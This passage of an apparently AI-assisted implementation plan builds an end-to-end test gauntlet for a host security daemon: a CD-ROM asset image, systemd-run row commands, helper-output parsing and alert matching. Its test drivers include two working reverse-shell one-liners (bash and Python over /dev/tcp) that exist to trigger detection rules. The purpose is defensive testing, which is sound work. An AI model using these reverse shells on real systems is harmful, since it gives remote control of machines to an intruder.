    if len(sys.argv) != 2:
        print("usage: autoload.py TOKEN", file=sys.stderr)
        sys.exit(2)
    sys.exit(run(sys.argv[1]))
```

Create `tests/e2e/gauntlet/drivers/as_pid.sh`:

```bash
#!/usr/bin/bash
# as_pid.sh TOKEN COMMAND [ARG...]: announce this pid the way the gauntlet's helpers do
# (gauntlet/src/gauntlet.h), then become COMMAND, so the alert it raises matches the row by
# pid (S5 §4.2): kill, umount, ln, chattr, modprobe.
printf 'GAUNTLET pid=%s token=%s\n' "$$" "$1"
shift
exec "$@"
```

Create `tests/e2e/gauntlet/drivers/revshell_bash.sh`:

```bash
#!/usr/bin/bash
# revshell_bash.sh HOST PORT TOKEN: the classic reverse shell, for the reverse-shell rows.
# bash opens a TCP connection to the harness's holding listener, then becomes `bash -i` with
# fds 0-2 on that socket (what stdio_socket sees) and the row's token in its argv. It reads
# commands from the socket; the harness never sends any.
exec /usr/bin/bash -i -s -- "$3" 0<>"/dev/tcp/$1/$2" 1>&0 2>&0
```

Create `tests/e2e/gauntlet/drivers/revshell_py.sh`:

```bash
#!/usr/bin/bash
# revshell_py.sh HOST PORT TOKEN: the Python pty shell, for the reverse-shell row: python3
# becomes the process with fds 0-2 on a TCP socket to the harness's holding listener and
# spawns bash on a pty, as an upgraded reverse shell does. The token is in its argv.
exec /usr/bin/python3 -c 'import pty; pty.spawn("/usr/bin/bash")' "$3" 0<>"/dev/tcp/$1/$2" 1>&0 2>&0
```

In `Makefile`, extend `BASH_SCRIPTS`: replace

```make
	tests/bats/fakes/findmnt tests/bats/fakes/installer iso/profiledef.sh iso/build-profile.sh \
	$(INSTALLER_LIBS)
```

with

```make
	tests/bats/fakes/findmnt tests/bats/fakes/installer iso/profiledef.sh iso/build-profile.sh \
	tests/e2e/gauntlet/drivers/as_pid.sh tests/e2e/gauntlet/drivers/revshell_bash.sh \
	tests/e2e/gauntlet/drivers/revshell_py.sh $(INSTALLER_LIBS)
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `49 passed`.

Run: `make shell-check`
Expected: exit 0, no shellcheck findings.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/gauntlet/drivers tests/e2e/test_gauntlet_unit.py Makefile
git commit -F - <<'MSG'
test(e2e): beacon report, DNS lookups, devices, autoload and reverse shells for the gauntlet

as_pid.sh announces its pid and becomes a stock command, so a kill, umount,
ln, chattr or modprobe is matched by pid. The reverse shells put fds 0-2 on a
TCP socket and carry the row's token in argv. The shell drivers are
shellchecked with the rest.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 12: The CD-ROM image and the host's tool check

**Files:**
- Modify: `tests/e2e/assets.py` (docstring, imports; `VOLUME`, `sha256sums`, `stage`, `build_iso`, `build_assets`, `static_link_works`, `tool_problems`, `__main__`)
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new section)

s4-v2 4.1: "A read-only CD-ROM image (xorriso) with static C helpers built on the host, the simulated beacon, and guest-side driver scripts." The image is `bin/<helper>`, `drivers/<file>` and a `SHA256SUMS` the guest checks after mounting it; Rock Ridge with `-r` makes every file readable and every executable executable by everyone (the user rows run helpers too). `tool_problems` is what the gauntlet module skips on and what `make e2e` checks before its first suite.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, add `import hashlib` and `import shutil` to the plain imports, change the assets import to

```python
from . import assets
from .assets import compile_helper, helper_names, is_static_elf
```

and append:

```python
# --- assets.py: the image and the tool check ---------------------------------------------

needs_xorriso = pytest.mark.skipif(shutil.which("xorriso") is None, reason="xorriso is not installed (pacman -S libisoburn)")


@needs_xorriso
def test_the_image_holds_static_helpers_drivers_and_their_sums(tmp_path: Path) -> None:
    iso = assets.build_assets(tmp_path / "work")

    assert iso == tmp_path / "work" / "assets.iso" and iso.is_file()
    out = tmp_path / "extracted"
    subprocess.run(
        ["xorriso", "-osirrox", "on", "-indev", str(iso), "-extract", "/", str(out)], check=True, capture_output=True
    )
    subprocess.run(["chmod", "-R", "u+w", str(out)], check=True)  # Rock Ridge extracts read-only
    helpers = sorted((out / "bin").iterdir())
    assert [p.name for p in helpers] == helper_names()
    assert all(is_static_elf(p) and os.access(p, os.X_OK) for p in helpers)
    drivers = sorted(p.name for p in assets.DRIVERS_DIR.iterdir() if p.is_file() and p.suffix in (".py", ".sh"))
    assert sorted(p.name for p in (out / "drivers").iterdir()) == drivers
    subprocess.run(["sha256sum", "--quiet", "-c", "SHA256SUMS"], cwd=out, check=True)
    assert "  bin/beacon\n" in (out / "SHA256SUMS").read_text()


def test_sha256sums_lists_every_file_relative_and_sorted(tmp_path: Path) -> None:
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin" / "b").write_bytes(b"x")
    (tmp_path / "a").write_bytes(b"")

    assert assets.sha256sums(tmp_path).splitlines() == [
        f"{hashlib.sha256(b'').hexdigest()}  a",
        f"{hashlib.sha256(b'x').hexdigest()}  bin/b",
    ]


def test_the_tool_check_names_what_the_host_lacks(tmp_path: Path) -> None:
    assert assets.static_link_works("cc")
    assert assets.tool_problems(which=lambda tool: None) == [
        "xorriso is not installed (pacman -S libisoburn)",
        "cc is not installed (pacman -S gcc)",
    ]
    broken = tmp_path / "cc"
    broken.write_text("#!/bin/sh\nexit 1\n")
    broken.chmod(0o755)
    assert assets.tool_problems(which=lambda tool: f"/usr/bin/{tool}", cc=str(broken)) == [
        f"{broken} cannot link a static binary: glibc's libc.a is missing"
    ]
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'image or sha256 or tool_check'`
Expected: 3 failed with `AttributeError: module 'e2e.assets' has no attribute 'build_assets'` (and `sha256sums`, `static_link_works`).

- [ ] **Step 3: Implement**

In `tests/e2e/assets.py`, replace the module docstring and imports with:

```python
"""The gauntlet's CD-ROM image (S5 §4.1): the static helpers of gauntlet/src, compiled on the
host — the installed system has no compiler — and linked statically, so the guest's glibc
need not match the host's; the guest drivers of gauntlet/drivers; and SHA256SUMS, checked in
the guest after the mount. A read-only ISO 9660 image (xorriso, Rock Ridge -r), labelled
AIOS_GAUNTLET, attached to the gauntlet's VM and mounted at /run/gauntlet:

    bin/<helper>     static ELF executables
    drivers/<file>   guest drivers, run through /usr/bin/python3 -I or /usr/bin/bash
    SHA256SUMS

`cd tests && python -m e2e.assets --check-tools` names what the host lacks to build it.
"""

from __future__ import annotations

import argparse
import hashlib
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Callable
```

Below `DRIVERS_DIR = …`, add:

```python
VOLUME = "AIOS_GAUNTLET"
```

Append after `is_static_elf`:

```python
def sha256sums(root: Path) -> str:
    """sha256sum's format for every file under `root`, relative and sorted."""
    files = sorted(
        (p for p in root.rglob("*") if p.is_file() and p.name != "SHA256SUMS"),
        key=lambda p: p.relative_to(root).as_posix(),
    )
    return "".join(f"{hashlib.sha256(p.read_bytes()).hexdigest()}  {p.relative_to(root).as_posix()}\n" for p in files)


def stage(staging: Path, cc: str = "cc") -> Path:
    """Fill `staging` with bin/<helper> (compiled, checked static), drivers/<file> and
    SHA256SUMS."""
    shutil.rmtree(staging, ignore_errors=True)
    (staging / "bin").mkdir(parents=True)
    for name in helper_names():
        exe = compile_helper(name, staging / "bin", cc)
        if not is_static_elf(exe):
            raise RuntimeError(f"{exe} is not statically linked")
    (staging / "drivers").mkdir()
    for driver in sorted(DRIVERS_DIR.iterdir()):
        if driver.is_file() and driver.suffix in (".py", ".sh"):
            shutil.copyfile(driver, staging / "drivers" / driver.name)
    (staging / "SHA256SUMS").write_text(sha256sums(staging))
    return staging


def build_iso(staging: Path, iso: Path, xorriso: str = "xorriso") -> Path:
    """A read-only ISO 9660 image of `staging`, labelled VOLUME. Rock Ridge with -r: every file
    readable and every executable executable by everyone, owned by root."""
    iso.unlink(missing_ok=True)
    proc = subprocess.run(
        [xorriso, "-as", "mkisofs", "-quiet", "-r", "-V", VOLUME, "-o", str(iso), str(staging)],
        capture_output=True,
        text=True,
    )
    if proc.returncode != 0:
        raise RuntimeError(f"xorriso exited {proc.returncode}:\n{proc.stderr}")
    return iso


def build_assets(workdir: Path, cc: str = "cc", xorriso: str = "xorriso") -> Path:
    """Compile, stage and pack the gauntlet's image: workdir/assets.iso."""
    workdir.mkdir(parents=True, exist_ok=True)
    return build_iso(stage(workdir / "staging", cc), workdir / "assets.iso", xorriso)


def static_link_works(cc: str = "cc") -> bool:
    with tempfile.TemporaryDirectory() as tmp:
        src, exe = Path(tmp) / "main.c", Path(tmp) / "main"
        src.write_text("int main(void) { return 0; }\n")
        built = subprocess.run([cc, "-static", "-o", str(exe), str(src)], capture_output=True)
        return built.returncode == 0 and is_static_elf(exe)


def tool_problems(which: Callable[[str], str | None] = shutil.which, cc: str = "cc") -> list[str]:
    """What the host lacks to build the image (empty when nothing)."""
    problems = []
    if which("xorriso") is None:
        problems.append("xorriso is not installed (pacman -S libisoburn)")
    if which(cc) is None:
        problems.append(f"{cc} is not installed (pacman -S gcc)")
    elif not static_link_works(cc):
        problems.append(f"{cc} cannot link a static binary: glibc's libc.a is missing")
    return problems


if __name__ == "__main__":
    # `make e2e` and `make e2e-gauntlet` check the tools first, so a missing one fails loudly
    # instead of skipping the gauntlet.
    parser = argparse.ArgumentParser(description="what the gauntlet's image still needs on this host")
    parser.add_argument("--check-tools", action="store_true", required=True)
    parser.parse_args()
    problems = tool_problems()
    for problem in problems:
        print(f"make e2e: {problem}", file=sys.stderr)
    sys.exit(1 if problems else 0)
```

- [ ] **Step 4: Run the tests and the check**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `52 passed` (on a host without xorriso: `51 passed, 1 skipped`).

Run: `cd tests && python3 -m e2e.assets --check-tools; echo "rc=$?"; cd ..`
Expected: `rc=0`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/assets.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's CD-ROM image and the host's tool check (S5 §4.1)

bin/ (static helpers), drivers/ and SHA256SUMS in a Rock Ridge ISO 9660 image
labelled AIOS_GAUNTLET; xorriso and a compiler that links statically are
checked before a VM starts.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Task 13: Row mechanics I — tokens, the lines that run a row, unit properties, the helper protocol

**Files:**
- Create: `tests/e2e/rows.py`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new section)

s4-v2 4.1: "User rows run in the user's own slice through `systemd-run --user --scope` (a `.service` would get §2.3's 30 s deadline mid-row); one row runs deliberately as a `system.slice` service". Binding amendment 5: the scope is made from inside a transient service of the user's manager, since the root shell cannot make a scope in another user's manager. s4-v2 4.2: match "by rule id and the row's pid or argv token"; a denied row asserts the helper's errno and no marker, a would-deny row the marker. This task builds the shell lines, the unit-property queries the invariants and the daemon checks use, and reads the helpers' output; Tasks 14–15 add the rest of `rows.py`. Every line takes stdin from `/dev/null`: the serial console belongs to the harness.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, add to the imports

```python
from . import rows
from .serial import Result
```

and append:

```python
# --- rows.py -----------------------------------------------------------------------------


class FakeClock:
    def __init__(self, t: float = 0.0):
        self.t = t
        self.sleeps: list[float] = []

    def now(self) -> float:
        return self.t

    def sleep(self, seconds: float) -> None:
        self.sleeps.append(seconds)
        self.t += seconds


def test_a_token_names_its_row_and_is_unique() -> None:
    a, b = rows.token("206"), rows.token("206")

    assert re.fullmatch(r"g206-[0-9a-f]{8}", a) and a != b


def test_helpers_and_drivers_run_from_the_assets_image() -> None:
    assert rows.helper("try_exec", "/tmp/x", "g") == ["/run/gauntlet/bin/try_exec", "/tmp/x", "g"]
    assert rows.driver("alerts.py", "cursor") == ["/usr/bin/python3", "-I", "/run/gauntlet/drivers/alerts.py", "cursor"]
    assert rows.driver("as_pid.sh", "g", "kill") == ["/usr/bin/bash", "/run/gauntlet/drivers/as_pid.sh", "g", "kill"]
    assert rows.sh(["a b", "c"]) == "'a b' c"


def test_a_user_row_runs_in_a_scope_of_the_users_own_manager() -> None:
    assert rows.user_cmd("tester", ["/run/gauntlet/bin/marker", "g 1"]) == (
        "systemd-run --user --machine=tester@ --quiet --collect --pipe --wait -- "
        "systemd-run --user --scope --quiet --collect -- /run/gauntlet/bin/marker 'g 1' </dev/null"
    )
    assert rows.user_cmd("tester", ["/tmp/b"], unit="g213-ab", wait=False) == (
        "systemd-run --user --machine=tester@ --quiet --collect --unit=g213-ab -- "
        "systemd-run --user --scope --quiet --collect --unit=g213-ab -- /tmp/b </dev/null"
    )
    with pytest.raises(ValueError, match="unit name"):
        rows.user_cmd("tester", ["/tmp/b"], wait=False)


def test_a_system_row_is_a_transient_service_and_units_are_queried_by_property() -> None:
    assert rows.system_unit_cmd(
        ["/usr/bin/sh", "-c", "a && b"], unit="g303-ab", properties=["PrivateTmp=yes"], wait=True
    ) == (
        "systemd-run --quiet --collect --unit=g303-ab --property=PrivateTmp=yes --pipe --wait -- "
        "/usr/bin/sh -c 'a && b' </dev/null"
    )
    assert rows.system_unit_cmd(
        ["/x"], unit="p", slice_="gauntletprobe.slice", properties=["DefaultDependencies=no"]
    ) == "systemd-run --quiet --collect --unit=p --slice=gauntletprobe.slice --property=DefaultDependencies=no -- /x </dev/null"
    assert rows.unit_prop_cmd("x.service", "MainPID") == "systemctl show --property=MainPID --value x.service"
    assert rows.unit_prop_cmd("x.service", "MainPID", user="tester") == (
        "systemctl --user --machine=tester@ show --property=MainPID --value x.service"
    )
    assert rows.stop_unit_cmd("a.scope", "a.service", user="tester") == (
        "systemctl --user --machine=tester@ stop a.scope a.service 2>/dev/null || true"
    )


def test_unit_properties_are_read_by_name() -> None:
    assert rows.props_cmd(rows.UNIT, "NRestarts", "MainPID") == (
        "systemctl show --property=NRestarts --property=MainPID aios-sentinel.service"
    )
    out = "MainPID=812\nNRestarts=0\nnoise\nEnvironment=A=1 B=2\nExecMainStartTimestampMonotonic=4123456\n"
    assert rows.parse_props(out) == {
        "MainPID": "812", "NRestarts": "0", "Environment": "A=1 B=2", "ExecMainStartTimestampMonotonic": "4123456"
    }


def test_the_helper_protocol_is_read_per_token() -> None:
    out = (
        "noise\nGAUNTLET pid=41 token=g1-a\nGAUNTLET pid=41 token=g1-a\n"
        "GAUNTLET pid=9 token=other\nGAUNTLET-OK g1-a\n"
    )

    assert rows.parse_helper(out, "g1-a") == rows.HelperResult((41,), True, None, None)
    refused = rows.parse_helper("GAUNTLET pid=7 token=g2-b\nGAUNTLET-ERR exec errno=1\n", "g2-b")
    assert refused == rows.HelperResult((7,), False, "exec", 1)
    assert rows.parse_helper("GAUNTLET-OK other\n", "g2-b").ok is False


def test_refused_and_ran_check_the_effect_not_just_the_exit_code() -> None:
    refused = "GAUNTLET pid=7 token=t\nGAUNTLET-ERR exec errno=1\n"
    rows.assert_refused(Result(3, refused), rows.parse_helper(refused, "t"))

    printed = "GAUNTLET pid=7 token=t\nGAUNTLET-OK t\n"
    with pytest.raises(AssertionError, match="success marker printed"):
        rows.assert_refused(Result(0, printed), rows.parse_helper(printed, "t"))
    other_errno = "GAUNTLET pid=7 token=t\nGAUNTLET-ERR exec errno=13\n"
    with pytest.raises(AssertionError, match="errno=1"):
        rows.assert_refused(Result(3, other_errno), rows.parse_helper(other_errno, "t"))
    with pytest.raises(AssertionError, match="never announced"):
        rows.assert_refused(Result(126, "Permission denied"), rows.parse_helper("Permission denied", "t"))

    rows.assert_ran(Result(0, printed), rows.parse_helper(printed, "t"))
    with pytest.raises(AssertionError, match="success marker and exit 0"):
        rows.assert_ran(Result(3, refused), rows.parse_helper(refused, "t"))


def test_map_refusals_are_the_eperm_ids() -> None:
    out = (
        "GAUNTLET pid=1 token=t\nGAUNTLET map id=3 errno=0\nGAUNTLET map id=7 errno=1\n"
        "GAUNTLET map id=8 errno=1\nGAUNTLET-OK t\n"
    )

    assert rows.map_refusals(out) == [7, 8]


def test_wait_until_polls_until_true_or_says_what_it_waited_for() -> None:
    clock = FakeClock()
    answers = iter([False, False, True])

    rows.wait_until(lambda: next(answers), 10, "x", clock=clock.now, sleep=clock.sleep)

    assert clock.t == 1.0
    with pytest.raises(AssertionError, match=r"the cgroup is still there \(after 2s\)"):
        rows.wait_until(lambda: False, 2, "the cgroup is still there", clock=clock.now, sleep=clock.sleep)


def test_the_dns_row_points_resolved_at_the_stub_and_back() -> None:
    lines = rows.dns_setup("enp0s2", 40123)

    assert lines[0] == "resolvectl dns enp0s2 10.0.2.2:40123"
    assert "resolvectl domain enp0s2 '~.'" in lines
    assert "resolvectl dnsovertls enp0s2 no" in lines and "resolvectl dnssec enp0s2 no" in lines
    assert rows.dns_teardown("enp0s2") == ["resolvectl revert enp0s2", "resolvectl flush-caches"]
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: collection fails with `ImportError: cannot import name 'rows' from 'e2e'`.

- [ ] **Step 3: Implement**

Create `tests/e2e/rows.py`:

```python
"""The gauntlet's row mechanics (S5 §4.2), kept apart from the VM so `make e2e-unit` covers
them: tokens, the shell lines that run a row as root or in the test user's own slice, unit
properties, the helpers' output protocol, the alert cursor and matching (poll, settle,
nothing else carries the row), the global invariants, the storm brake, the refusal table,
the budget, SysRq, shutdown and beacon arithmetic, and the failure dump."""

from __future__ import annotations

import re
import secrets
import shlex
import time
from dataclasses import dataclass
from typing import Callable, Sequence

from .serial import Result

ASSETS = "/run/gauntlet"
BIN = f"{ASSETS}/bin"
DRIVERS = f"{ASSETS}/drivers"
# QEMU user networking's address for the host.
HOST_IP = "10.0.2.2"
UNIT = "aios-sentinel.service"
SLICE = "aios_sentinel.slice"
QUARANTINE_SLICE = "/sys/fs/cgroup/aios-sentinel.slice"
RUN_QUARANTINE = "/run/aios-sentinel/quarantine"
EPERM = 1
EROFS = 30


def token(row: str) -> str:
    """A token for one run of one row, g<row>-<8 hex digits>: unique, and safe in argv, unit
    names, file names, cgroup names and DNS labels."""
    return f"g{row}-{secrets.token_hex(4)}"


def helper(name: str, *args: str) -> list[str]:
    """argv of a static helper on the assets image."""
    return [f"{BIN}/{name}", *args]


def driver(name: str, *args: str) -> list[str]:
    """argv of a guest driver: Python ones under /usr/bin/python3 -I, shell ones under
    /usr/bin/bash (the reverse shells need its /dev/tcp)."""
    path = f"{DRIVERS}/{name}"
    if name.endswith(".py"):
        return ["/usr/bin/python3", "-I", path, *args]
    return ["/usr/bin/bash", path, *args]


def sh(argv: Sequence[str]) -> str:
    """One shell line for argv."""
    return shlex.join(argv)


def user_cmd(user: str, argv: Sequence[str], *, unit: str | None = None, wait: bool = True) -> str:
    """The line that runs argv as `user` in the user's own slice, in a scope (S5 §4.1): a
    transient service of the user's manager (systemd-run --user --machine=USER@) runs
    `systemd-run --user --scope`, which moves itself into a new scope in app.slice and becomes
    argv — so the outer service's main process is argv. A scope, not a service: §2.3 gives a
    quarantine holding a service's process a 30 s deadline, which would kill a frozen row
    before its release. With wait, the outer systemd-run passes the output through and exits
    with argv's status; without, the named service (and its scope, of the same name) runs on
    in the background. stdin is /dev/null: the console belongs to the harness."""
    if not wait and unit is None:
        raise ValueError("a background row needs a unit name to find it again")
    outer = ["systemd-run", "--user", f"--machine={user}@", "--quiet", "--collect"]
    inner = ["systemd-run", "--user", "--scope", "--quiet", "--collect"]
    if unit is not None:
        outer.append(f"--unit={unit}")
        inner.append(f"--unit={unit}")
    if wait:
        outer += ["--pipe", "--wait"]
    return f"{shlex.join([*outer, '--', *inner, '--', *argv])} </dev/null"


def system_unit_cmd(
    argv: Sequence[str],
    *,
    unit: str,
    properties: Sequence[str] = (),
    slice_: str | None = None,
    wait: bool = False,
) -> str:
    """The line that runs argv as a transient system service, as root (system.slice unless
    slice_ names another)."""
    cmd = ["systemd-run", "--quiet", "--collect", f"--unit={unit}"]
    if slice_ is not None:
        cmd.append(f"--slice={slice_}")
    cmd += [f"--property={p}" for p in properties]
    if wait:
        cmd += ["--pipe", "--wait"]
    return f"{shlex.join([*cmd, '--', *argv])} </dev/null"


def _systemctl(user: str | None) -> list[str]:
    return ["systemctl", "--user", f"--machine={user}@"] if user else ["systemctl"]


def unit_prop_cmd(unit: str, prop: str, user: str | None = None) -> str:
    return shlex.join([*_systemctl(user), "show", f"--property={prop}", "--value", unit])


def props_cmd(unit: str, *props: str, user: str | None = None) -> str:
    """systemctl show of several properties, one NAME=VALUE line each (parse_props)."""
    return shlex.join([*_systemctl(user), "show", *(f"--property={p}" for p in props), unit])


def parse_props(output: str) -> dict[str, str]:
    props = {}
    for line in output.splitlines():
        name, sep, value = line.partition("=")
        if sep:
            props[name] = value
    return props


def stop_unit_cmd(*units: str, user: str | None = None) -> str:
    """Stop a row's units; one that is already gone is no error."""
    return f"{shlex.join([*_systemctl(user), 'stop', *units])} 2>/dev/null || true"


_ANNOUNCE = re.compile(r"^GAUNTLET pid=(\d+) token=(\S+)$", re.M)
_OK = re.compile(r"^GAUNTLET-OK (\S+)$", re.M)
_ERR = re.compile(r"^GAUNTLET-ERR (\S+) errno=(\d+)$", re.M)
_MAP = re.compile(r"^GAUNTLET map id=(\d+) errno=(\d+)$", re.M)


@dataclass(frozen=True)
class HelperResult:
    """What a helper printed for one row (gauntlet/src/gauntlet.h)."""

    pids: tuple[int, ...]
    ok: bool
    err_step: str | None
    errno: int | None


def parse_helper(output: str, row_token: str) -> HelperResult:
    """The helper lines of `output` that belong to row_token: every pid announced (an exec
    keeps the pid, so a marker announces the same one again), the success marker, and the
    refused step."""
    pids = tuple(dict.fromkeys(int(m.group(1)) for m in _ANNOUNCE.finditer(output) if m.group(2) == row_token))
    ok = any(m.group(1) == row_token for m in _OK.finditer(output))
    err = _ERR.search(output)
    return HelperResult(pids, ok, err.group(1) if err else None, int(err.group(2)) if err else None)


def assert_refused(result: Result, parsed: HelperResult, step: str = "exec", errno: int = EPERM) -> None:
    """A denied row's effect (S5 §4.2): the helper ran, its step failed with `errno` and exit
    3, and the success marker never printed."""
    assert parsed.pids, f"the helper never announced itself:\n{result.output}"
    assert not parsed.ok, f"the success marker printed, so nothing was refused:\n{result.output}"
    got = (result.rc, parsed.err_step, parsed.errno)
    assert got == (3, step, errno), f"want exit 3 with {step} errno={errno}, got {got}:\n{result.output}"


def assert_ran(result: Result, parsed: HelperResult) -> None:
    """A would-deny or alert-only row's effect: the step went through."""
    assert parsed.pids, f"the helper never announced itself:\n{result.output}"
    assert result.rc == 0 and parsed.ok, f"want the success marker and exit 0, got exit {result.rc}:\n{result.output}"


def map_refusals(output: str) -> list[int]:
    """The map ids bpf_tamper map-ids was refused with EPERM. Root passes every kernel check,
    so only the self-guard refuses, and only Sentinel's maps."""
    return [int(m.group(1)) for m in _MAP.finditer(output) if int(m.group(2)) == EPERM]


def wait_until(
    check: Callable[[], bool],
    timeout: float,
    what: str,
    *,
    clock: Callable[[], float] = time.monotonic,
    sleep: Callable[[float], None] = time.sleep,
    interval: float = 0.5,
) -> None:
    """Poll `check` until it holds; fail with `what` after `timeout` seconds."""
    deadline = clock() + timeout
    while not check():
        if clock() >= deadline:
            raise AssertionError(f"{what} (after {timeout:.0f}s)")
        sleep(interval)


def dns_setup(link: str, port: int) -> list[str]:
    """resolved's lines that send every lookup to the host's stub (S5 §4.1): the stub as the
    link's server, routing domain ~. and the default route, so the link wins over the global
    servers; DNS over TLS and DNSSEC off on the link — the base turns DoT on globally
    (base/resolved.conf.d/90-aios-dot.conf), which would speak TLS to the stub."""
    q = shlex.quote(link)
    return [
        f"resolvectl dns {q} {HOST_IP}:{port}",
        f"resolvectl domain {q} '~.'",
        f"resolvectl default-route {q} yes",
        f"resolvectl dnsovertls {q} no",
        f"resolvectl dnssec {q} no",
        "resolvectl flush-caches",
    ]


def dns_teardown(link: str) -> list[str]:
    """The link back to its defaults."""
    return [f"resolvectl revert {shlex.quote(link)}", "resolvectl flush-caches"]
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `62 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/rows.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's row lines, unit properties and helper protocol (S5 §4.1-4.2)

User rows run in a scope of the user's own manager (systemd-run --user --scope,
nested in a transient user service): a quarantine of a scope's process has no
§2.3 deadline. A refused row must show its step, errno and exit 3 with no
success marker, a would-deny row the marker.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 14: Row mechanics II — cursors, matching, poll and settle, the global invariants

**Files:**
- Modify: `tests/e2e/rows.py` (imports; `Cursor`, `CURSOR_CMD`, `parse_cursor`, `parse_alerts`, `alert_seconds`, `summarize`, `Row`, `Expect`, `missing`, `found`, `unexpected`, `AlertWatch`, `Frozen`, `Invariants`, `INVARIANT_PROPS`, `FORBIDDEN_RULES`, `invariant_problems`)
- Modify: `tests/e2e/test_gauntlet_unit.py` (new tests at the end of the rows section)

s4-v2 4.2: "The hash of the last alert before the row; poll until the expected alert appears, settle, then check no other alert carried the row's token. Match by rule id and the row's pid or argv token, never by rule id alone." `Row.carries` is that key: the alert's process is one of the row's pids, or its process (argv, unit), event or message names the token or one of the row's marks (a quarantine id). `Expect` adds the rule id, the outcome and event fields; its `where` replaces the key only for alerts that carry neither pid nor token (a lockdown gap's length, PID 1 as the actor of `systemctl kill`). A row remembers every `Expect` it was given, so a later settle check of a multi-step row does not flag its own earlier alerts. "Global invariants after every row: `NRestarts=0`, the daemon's MainPID and start time unchanged, and no `unclean-restart`, `sensor-overflow` or `lockdown-gap` alert since the gauntlet started" — `invariant_problems` names each breach.

- [ ] **Step 1: Write the failing tests**

Append to the rows section of `tests/e2e/test_gauntlet_unit.py`:

```python
def an_alert(
    rule: str, outcome: str = "alerted", pid: int | None = None, argv: str = "", event: dict | None = None,
    message: str = "", ts: str = "2026-12-04T12:00:00.000Z", id_: str = "A", unit: str = "",
) -> dict:
    alert = {"id": id_, "ts": ts, "rule": rule, "severity": "high", "outcome": outcome,
             "event": event or {}, "message": message, "hash": "h"}
    if pid is not None:
        alert["process"] = {"pid": pid, "exe": "/x", "argv": argv, "uid": 1000, "unit": unit}
    return alert


def a_row(pids: set[int] | None = None) -> rows.Row:
    return rows.Row("203", "g203-ab", rows.Cursor("h0", "2026-12-04T12:00:00.000Z", "s=1"), set(pids or ()))


class FakeStore:
    """alerts.py after <cursor>, growing on a schedule of (fake time, alert)."""

    def __init__(self, clock: FakeClock, schedule: list[tuple[float, dict]]):
        self.clock, self.schedule = clock, schedule
        self.cursors: list[rows.Cursor] = []

    def fetch(self, cursor: rows.Cursor) -> list[dict]:
        self.cursors.append(cursor)
        return [alert for t, alert in self.schedule if t <= self.clock.t]


def test_the_cursor_holds_the_alert_hash_its_time_and_the_journal_cursor() -> None:
    out = '{"hash": "abc", "ts": "2026-12-04T12:00:00.000Z"}\nsentineld: last line\n-- cursor: s=12;i=34\n'

    assert rows.parse_cursor(out) == rows.Cursor("abc", "2026-12-04T12:00:00.000Z", "s=12;i=34")
    assert rows.CURSOR_CMD == (
        "/usr/bin/python3 -I /run/gauntlet/drivers/alerts.py cursor; "
        "journalctl -n1 -o cat --show-cursor --no-pager"
    )
    with pytest.raises(AssertionError, match="no alert cursor"):
        rows.parse_cursor("-- cursor: s=1\n")


def test_alerts_are_read_one_per_line_with_their_time() -> None:
    a, b = rows.parse_alerts(
        '{"rule": "a", "ts": "2026-12-04T12:00:01.500Z"}\nnoise\n{"rule": "b", "ts": "2026-12-04T12:00:00.000Z"}\n'
    )

    assert rows.alert_seconds(a) - rows.alert_seconds(b) == 1.5
    assert "exec-tmp would-deny pid=42" in rows.summarize([an_alert("exec-tmp", "would-deny", pid=42)])
    assert rows.summarize([]) == "  (none)"


def test_a_row_is_carried_by_its_pid_its_token_or_its_marks() -> None:
    row = a_row({42})

    assert row.carries(an_alert("exec-tmp", pid=42))
    assert row.carries(an_alert("exec-tmp", pid=7, argv="/tmp/x g203-ab"))
    assert row.carries(an_alert("reverse-shell", pid=7, unit="g203-ab.scope"))
    assert row.carries(an_alert("config-changed", event={"commit": "g203-ab"}))
    assert not row.carries(an_alert("exec-tmp", pid=7, argv="/tmp/y"))
    row.marks.append("01JQ")
    assert row.carries(an_alert("quarantine-expired", event={"quarantine": "01JQ"}))


def test_an_expectation_needs_rule_outcome_event_and_the_rows_key() -> None:
    row = a_row({42})
    expect = rows.Expect("self-guard", "denied", event={"guard": "bpf-fd"})

    assert expect.matches(an_alert("self-guard", "denied", pid=42, event={"guard": "bpf-fd"}), row)
    assert not expect.matches(an_alert("self-guard", "denied", pid=42, event={"guard": "file"}), row)
    assert not expect.matches(an_alert("self-guard", "alerted", pid=42, event={"guard": "bpf-fd"}), row)
    # Never by rule id alone: another process's refusal is not this row's.
    assert not expect.matches(an_alert("self-guard", "denied", pid=9, event={"guard": "bpf-fd"}), row)
    pid1 = rows.Expect("self-guard", "denied", event={"guard": "signal"}, where=lambda a: a["process"]["pid"] == 1)
    assert pid1.matches(an_alert("self-guard", "denied", pid=1, event={"guard": "signal"}), row)
